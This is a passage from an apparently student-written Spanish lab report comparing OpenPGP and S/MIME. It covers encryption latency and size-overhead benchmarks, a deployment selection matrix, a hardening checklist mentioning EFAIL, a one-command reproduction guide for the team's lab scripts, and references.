| **100 KB** (`102.400 B`) | **7,17 ms** | **12,27 ms** | 18,77 ms | 19,23 ms | **1.244 B** (`1,2%`) | 139.153 B (`135,9%`) | 192.810 B (`188,3%`) |
| **1.000 KB** (`1.024.000 B`) | **17,90 ms** | **10,69 ms** | 19,26 ms | 22,57 ms | **6.330 B** (`0,6%`) | 1.387.287 B (`135,5%`) | 1.882.810 B (`183,9%`) |
| **5.000 KB** (`5.120.000 B`) | **25,46 ms** | **15,99 ms** | 47,63 ms | 58,58 ms | **28.800 B** (`0,6%`) | 6.934.550 B (`135,4%`) | 9.393.909 B (`183,5%`) |

![Evidencia 1: Benchmarking Criptográfico de Latencia y Proporción de Tamaño del Sobre Digital (OpenPGP vs S/MIME)](evidencias/evidencia_1_benchmark_openpgp_vs_smime.png)

### Análisis Crítico de los Resultados Experimentales:

1. **Superioridad en Velocidad de OpenPGP con Curvas Elípticas (`Ed25519/Cv25519`):** Para un adjunto de **5 MB**, OpenPGP completa la compresión, firma SHA-512 y cifrado AES-256 en **25,46 ms** (y el descifrado+verificación en **15,99 ms**), frente a los **47,63 ms** de cifrado y **58,58 ms** de descifrado de S/MIME con RSA-3072 (**OpenPGP es un 72,7% más rápido en recepción**). Esto se debe tanto al menor coste matemático de `Ed25519/Cv25519` frente a la exponenciación modular RSA-3072 como a que, al comprimir previamente el texto, AES-256 tiene que cifrar muchos menos bloques de 128 bits.
2. **El Efecto Multiplicador de la Doble Codificación Base64 en S/MIME (`183,5%`) frente a la Compresión Previa en OpenPGP:**
   * Cuando desactivamos la compresión en OpenPGP (`--compress-algo none`), el archivo cifrado en armadura ASCII ocupa un **135,4%** del tamaño original (exactamente el `+33,3%` teórico de la codificación Base64 de 6 bits por carácter más cabeceras de paquetes).
   * En **S/MIME**, el patrón estándar `Sign-then-Encrypt` codifica primero el mensaje firmado en Base64 (`+33,3%`) e incrusta el certificado X.509 completo del firmante, y a continuación cifra ese bloque MIME resultante y vuelve a codificarlo en Base64 (`1,333 × 1,333 ≈ 1,78`), provocando una expansión del **183,5%** (**un adjunto de 5 MB se convierte en un correo de 9,39 MB**, acercándose peligrosamente a los límites de cuota de servidores SMTP).
   * Por el contrario, al mantener activa la compresión `ZLIB` nativa de OpenPGP (*Tema 3 — Parte 4, pág. 6*), documentos clínicos textuales, XML/HL7, JSON o CSV se comprimen drásticamente antes de cifrarse.

---

## 8. Guía de Decisión Estratégica para el CISO y Conclusiones

### 8.1. Matriz de Selección Tecnológica según el Escenario Organizativo

| Criterio de Arquitectura / Gobierno | Recomendación: **OpenPGP (GnuPG)** | Recomendación: **S/MIME (PKI X.509v3)** |
| :--- | :--- | :--- |
| **Comunicaciones Internas en Corporación / Hospital con Active Directory / MDM** | Menos adecuado: requiere que cada empleado gestione su anillo y valide *fingerprints* manualmente. | **ÓPTIMO:** Despliegue transparente de certificados X.509 desde la CA corporativa y revocación centralizada por CRL/OCSP. |
| **Intercambio con Investigadores Externos, Equipos CERT / Red Team y Software Libre** | **ÓPTIMO:** No requiere federar CAs entre distintas organizaciones; distribución ágil mediante *Web Key Directory (WKD)* y *Fingerprints*. | Menos adecuado: requiere adquirir certificados de CAs públicas comerciales para cada buzón o federar raíces de confianza. |
| **Transmisión Automatizada de Grandes Volúmenes de Logs, Backups o Ficheros Clínicos (HL7/JSON)** | **ÓPTIMO:** La tubería streaming de un solo paso (`Tag 8 Compressed` + `Tag 4 One-Pass-Sig` + `Tag 18 SEIPD`) ahorra ancho de banda y memoria. | Menos adecuado: el anidamiento MIME Base64 incrementa el tráfico de red en un `+83,5%`. |

### 8.2. Decálogo de Hardening (Buenas Prácticas Verificadas por el ST-3)

1. **Priorizar Curvas Elípticas (`Ed25519` / `Cv25519` o `P-256`) o `RSA >= 3072 bits`**, descartando claves RSA-1024 y hashes MD5/SHA-1.
2. **Exigir protección de integridad del criptograma (`MDC Tag 19` o `AEAD OCB` en OpenPGP; `AES-256-GCM` en S/MIME v4.0)** y mantener actualizados los clientes de correo para bloquear ataques de maleabilidad tipo **EFAIL**.
3. **Activar *Protected Headers / Memory Hole*** en los clientes MUA para evitar la fuga del asunto (`Subject:`) en capturas Wireshark.
4. **Prohibir el flag `--trust-model always`** en scripts automatizados, forzando la validación de firmas en la *Web of Trust* o cadena X.509.
5. **Integrar escaneo antivirus post-descifrado (ClamAV Hook en Endpoint/MUA)** para neutralizar malware oculto dentro de sobres cifrados.

---

## 9. Guía Rápida de Reproducción y Evaluación para el Cluster (CAI-4)

Para facilitar la revisión y calificación por parte de los demás **Security Teams del Cluster** y del profesorado, todo el laboratorio práctico entregado en la carpeta `laboratorio/` es **100% autónomo y verificable en menos de 10 segundos** con un único comando:

```bash
# Ejecuta los 4 laboratorios (OpenPGP, S/MIME PKI, Red Team EFAIL/Spoofing/ClamAV y Benchmark)
$ python3 laboratorio/run_all_tests.py
```

| Script / Documento Entregado | Propósito y Verificación Práctica | Resultado Verificado |
| :--- | :--- | :---: |
| `laboratorio/01_openpgp_gnupg_lab.py` | Ciclo completo GnuPG: claves Ed25519/Cv25519, Web of Trust, Sobre Digital, `--list-packets` y revocación `.rev`. | **PASS (100%)** |
| `laboratorio/02_smime_pki_lab.py` | Ciclo completo S/MIME: Root CA X.509v3, firma y sobre PKCS#7/CMS, inspección ASN.1 y bloqueo por CRL. | **PASS (100%)** |
| `laboratorio/03_redteam_auditoria_ataques.py` | Auditoría Red Team (Entropía Shannon, Key Spoofing, Bit-Flipping EFAIL/MDC y Malware EICAR + ClamAV Hook). | **PASS (100%)** |
| `laboratorio/04_benchmark_y_evidencias.py` | Benchmarking empírico (10 KB a 5 MB) y regeneración automática de las 3 figuras de evidencia en `evidencias/`. | **PASS (100%)** |
| `ST-3-CAI4-Anexos.pdf` | Anexo de referencia (fuera del límite de 15 páginas) con volcados completos RFC 4880, ASN.1 CMS y trazas de consola. | **VERIFICADO** |

---

## 10. Referencias Bibliográficas y Webgráficas

1. **Material Docente Oficial SSII (Universidad de Sevilla, 2026/2027):** *Tema 2: Integridad de la Información (Partes 1–3)* y *Tema 3: Confidencialidad de la Información (Partes 1–5, esp. Parte 4: Protocolos Seguros, PGP, OpenPGP, S/MIME y Wireshark)*. Dpto. LSI, ETSII.
2. **INCIBE / OSI (2021):** *Guía de Glosario de Ciberseguridad*. Instituto Nacional de Ciberseguridad (incluida en `Fuentes y Transparencias`).
3. **IETF RFC 4880 & RFC 9580 (2007 / 2024):** *OpenPGP Message Format* & *OpenPGP Crypto-Refresh*. Internet Engineering Task Force.
4. **IETF RFC 8551 & RFC 5652 (2019 / 2009):** *S/MIME Version 4.0 Message Specification* & *Cryptographic Message Syntax (CMS)*.
5. **Poddebniak, D. et al. (USENIX Security 2018):** *EFAIL: Breaking S/MIME and OpenPGP Email Encryption using Exfiltration Channels* (CVE-2017-17688 / CVE-2017-17689).
